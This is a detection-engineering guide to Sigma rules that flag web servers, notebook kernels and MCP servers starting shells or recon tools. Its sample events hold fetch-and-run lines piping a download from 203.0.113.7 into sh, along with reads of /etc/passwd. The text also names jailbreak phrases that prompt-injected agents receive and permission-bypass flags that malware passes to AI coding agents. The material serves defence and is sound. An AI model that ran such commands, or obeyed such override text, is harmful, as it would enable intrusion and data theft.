---
icon: hunt
title: Suspicious process lineage
description: Alert when a process that serves requests starts a shell or a recon tool.
badges: ["process_creation", "ParentImage", "filters"]
attack: ["T1505.003"]
---

> [!TIP] Do this
> Pair the parent with the child. Alert when a web server, app server, notebook kernel or MCP server starts a recon tool, or starts a shell whose command line runs one. Keep the few legitimate pairs in a [filter file](/docs/pipelines/filters) that matches exact command lines. The final rule and filter are [below](#parent-and-child-together).

A web shell, a notebook exploit and a prompt-injected agent all end the same way. Something that should only answer requests runs `sh -c`, then `whoami`, `id`, `uname -a` and `curl`. The attacker chooses the exploit, the payload and the prompt wording, and each of those is cheap to change. The process tree is harder to change, because code running inside `apache2` or a Jupyter kernel has `apache2` or the kernel as its parent, whatever the payload is. That puts lineage near the top of the [Pyramid of Pain](/docs/principles/behaviour), and it works the same against a human operator and an autonomous one.

> [!FIELD] Sysdig, 2026
> Sysdig reported that [CVE-2026-39987](https://www.sysdig.com/blog/marimo-oss-python-notebook-rce-from-disclosure-to-exploitation-in-under-10-hours), a pre-authentication flaw in the marimo notebook's terminal WebSocket, was exploited about ten hours after disclosure. The attacker got an interactive shell whose parent was the marimo server. No signature existed that early. The stable fact was the process tree: a shell whose parent was a notebook server.

## The naive rule

The rule you'd write first alerts on recon tools wherever they run. The test events are seven process starts from Linux servers. Four are attacks through a web server, an app server, a Jupyter kernel and an MCP server. Three are routine.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="6-11"
title: Recon commands
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
```

Three of seven behave as expected. The rule pages on every administrator who types `whoami`, and it misses three of the four attacks. The app server ran `curl`, which is not on the list, and the kernel and the MCP server ran their recon inside `sh -c`, so the process that started was `/bin/sh`. Before reading on, try to fix it: the parent tells you which `whoami` matters, and a shell's command line tells you what it was asked to run.

## Parent and child together

The fix has two halves. The parent selections name the processes that serve requests: web servers by image, and Java, Python or Node runtimes by what their command line says they're running, such as `catalina` for Tomcat. The child selections accept either a recon tool, or a shell whose command line contains one. `1 of selection_parent_*` and `1 of selection_child_*` keep the halves independent, so adding a parent does not weaken the child check.

The health check is the one routine pair left. You move it to a filter file, and the filter matches the exact command line with no wildcards. An attacker who wants that exclusion can only run that one harmless `curl`.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-46"
title: Request-serving process starts recon
id: 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40
logsource:
  product: linux
  category: process_creation
detection:
  selection_parent_server:
    ParentImage|endswith:
      - '/httpd'
      - '/apache2'
      - '/nginx'
      - '/lighttpd'
      - '/caddy'
  selection_parent_runtime:
    ParentCommandLine|contains:
      - 'php-fpm'
      - 'catalina'
      - 'ipykernel_launcher'
      - 'jupyter'
      - 'marimo'
      - 'uvicorn'
      - 'gunicorn'
      - 'mcp'
  selection_child_tool:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
      - '/hostname'
      - '/printenv'
      - '/curl'
      - '/wget'
      - '/nc'
  selection_child_shell:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
    CommandLine|contains:
      - 'whoami'
      - 'uname'
      - 'printenv'
      - '/etc/passwd'
      - 'curl '
      - 'wget '
  condition: 1 of selection_parent_* and 1 of selection_child_*
level: high
```
```json events
[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
```
```yaml filter focus="6-12"
title: Contoso Tomcat health check
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40 # Request-serving process starts recon
  selection:
    ParentImage: '/usr/lib/jvm/java-17-openjdk-amd64/bin/java'
    Image: '/usr/bin/curl'
    CommandLine: 'curl -sf http://localhost:8080/health'
  condition: not selection
```

PHP's `mail()` runs `sendmail` through `sh -c`, and the rule ignores it without a filter because that shell runs no recon. Delete the filter tab's `selection` and the health check alerts again. That is the size of the gap you are accepting.

> [!WARNING] Filter on exact values the attacker cannot extend
> `CommandLine|contains: 'localhost:8080/health'` would also exclude `curl -sf http://localhost:8080/health; curl http://203.0.113.7/x | sh`. Exact matches and the parent image keep the exclusion to the one command you reviewed. The [encoded commands](/docs/deeper/encoded#excluding-by-parent) page makes the same point for Windows.

## Limits of lineage

- **One hop only.** Most schemas carry the parent and nothing above it. An interactive shell, like the marimo terminal, alerts only if the shell's own command line gives it away. The commands typed into it have `bash` as their parent. Defender's `DeviceProcessEvents` adds `InitiatingProcessParentFileName`, and Elastic Defend records `process.Ext.ancestry`, so on those platforms add a native grandparent rule.
- **Runtimes are generic.** A bare `/python3`, `/node` or `/java` parent is every script and build job on the box. Name the runtime by its command line, as `selection_parent_runtime` does, and add your own app servers to it.
- **Coding agents on laptops.** Claude Code, Cursor and similar coding agents exist to run shells. Scope this rule to servers, where an agent or MCP server has no business running `whoami`, and leave laptops to content rules.
- **Masquerading parents.** A process named `nginx` in `/tmp` passes the parent check. Pair this rule with the location checks on [process masquerading](/docs/deeper/masquerading).

## Lineage or prompt text

Elastic's [Potential Prompt Injection Coercing Shell Execution](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/execution_prompt_injection_coercing_shell_execution.toml) takes the other approach. It alerts when a shell or interpreter starts under a parent whose command line contains jailbreak phrases such as `ignore previous instructions` or `do anything now`, across 56 patterns. It catches injected agents on developer laptops, where lineage alone is noise.

It also depends on wording the attacker writes and can rephrase, and on the prompt reaching a command line at all. Injection through a fetched web page or an MCP tool result does not appear there. You're better off running both: lineage on servers as the high-confidence alert, and Elastic's phrase list on workstations as a lower-severity signal. You should follow either with the [egress](/docs/deeper/egress) rule, as the `curl` to a public address is usually the next event.

## Hunting tips

If auditd is your Linux process source, you get a `ppid` on each `execve` record but no parent path to match. NSA and ASD's web shell guidance, and SigmaHQ's Webshell Remote Command Execution rule, solve that by auditing `execve` for the web server's user ID instead. Find the user with `apachectl -S` (`www-data` is uid 33 on Debian and Ubuntu), add `-a always,exit -F arch=b64 -S execve -F euid=33 -k detect_execve_www`, and every program the web server runs carries that key, whatever its parent.

On IIS, expect `w3wp.exe` to start the C# and Visual Basic compilers when ASP.NET compiles pages. Microsoft's own web shell hunting queries exclude those compilers and `php-cgi.exe` by name, and treat `w3wp.exe` running `whoami`, `net` or `query` as "typically a strong early indicator of web shell activity". Copy that split into a Windows version of this rule: exclude `csc.exe` and `vbc.exe` under `w3wp.exe` in a filter file, and keep the recon tools in the child selection.

Malware can also start the coding agent itself. Snyk's analysis of the malicious Nx packages from August 2025 reports that the payload ran locally installed AI command-line tools with permission-bypass flags, namely `--dangerously-skip-permissions`, `--yolo` and `--trust-all-tools`. On developer laptops, hunt for those flags where the parent is `node` or a package manager script.

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Webshell Detection With Command Line Keywords](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_webshell_recon_commands_and_processes.yml) | SigmaHQ/sigma | The Windows version: IIS, PHP, nginx and Tomcat parents running recon keywords |
| [Suspicious Java Children Processes](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_susp_java_children.yml) | SigmaHQ/sigma | Any Linux `java` parent starting a shell, `curl`, `wget` or Python, by command line |
| [Webshell Remote Command Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/auditd/syscall/lnx_auditd_web_rce.yml) | SigmaHQ/sigma | auditd `execve` by the web server's user ID, for hosts with no parent image |
| [Suspicious Child Process Of SQL Server](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mssql_susp_child_process.yml) | SigmaHQ/sigma | `sqlservr.exe` starting shells and recon tools, the database version of the same lineage |
| [Linux LOLBin - Curl or Wget Spawned by Unexpected Parent Process](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/lolbins-curl-wget-python-netcat/linux_lolbin_curl_wget_unexpected_parent.yml) | dcrowder252/threat-hunting-detections | Experimental. Web servers, databases and runtimes starting `curl` or `wget` |
| [Linux Suspicious Child Process from Node.js - React2Shell](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2025/Exploits/CVE-2025-55182/proc_creation_lnx_exploit_cve_2025_55182_susp_nodejs_server_child_process.yml) | SigmaHQ/sigma | Experimental. Next.js and React server processes starting recon tools, scoped by parent command line as `selection_parent_runtime` is here |

## References

- [SigmaHQ: Linux Webshell Indicators](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_webshell_detection.yml)
- [SigmaHQ: Suspicious Process By Web Server Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_webshell_susp_process_spawned_from_webserver.yml)
- [Elastic: Potential Prompt Injection Coercing Shell Execution](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/execution_prompt_injection_coercing_shell_execution.toml)
- [Sysdig: marimo RCE from disclosure to exploitation in under 10 hours](https://www.sysdig.com/blog/marimo-oss-python-notebook-rce-from-disclosure-to-exploitation-in-under-10-hours)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [ATT&CK T1505.003: Web Shell](https://attack.mitre.org/techniques/T1505/003/)
- [ATT&CK T1059.004: Unix Shell](https://attack.mitre.org/techniques/T1059/004/)
- [Microsoft: Web shell attacks continue to rise](https://www.microsoft.com/en-us/security/blog/2021/02/11/web-shell-attacks-continue-to-rise/)
- [NSA and ASD: Mitigating web shells](https://github.com/nsacyber/Mitigating-Web-Shells)
- [Elastic Security Labs: Living off the coding agent, two tales of tunnels and LaunchAgents](https://www.elastic.co/security-labs/coding-agent-launchagent-tunnel-detection)
- [Wiz: s1ngularity's Aftermath, AI, TTPs, and Impact in the Nx Supply Chain Attack](https://wiz.io/blog/s1ngularitys-aftermath)
- [Snyk: Weaponizing AI coding agents for malware in the Nx malicious package](https://snyk.io/jp/blog/weaponizing-ai-coding-agents-for-malware-in-the-nx-malicious-package/)
- [Google Cloud: Beyond source code, the files AI coding agents trust and attackers exploit](https://cloud.google.com/blog/products/identity-security/beyond-source-code-the-files-ai-coding-agents-trust-and-attackers-exploit)
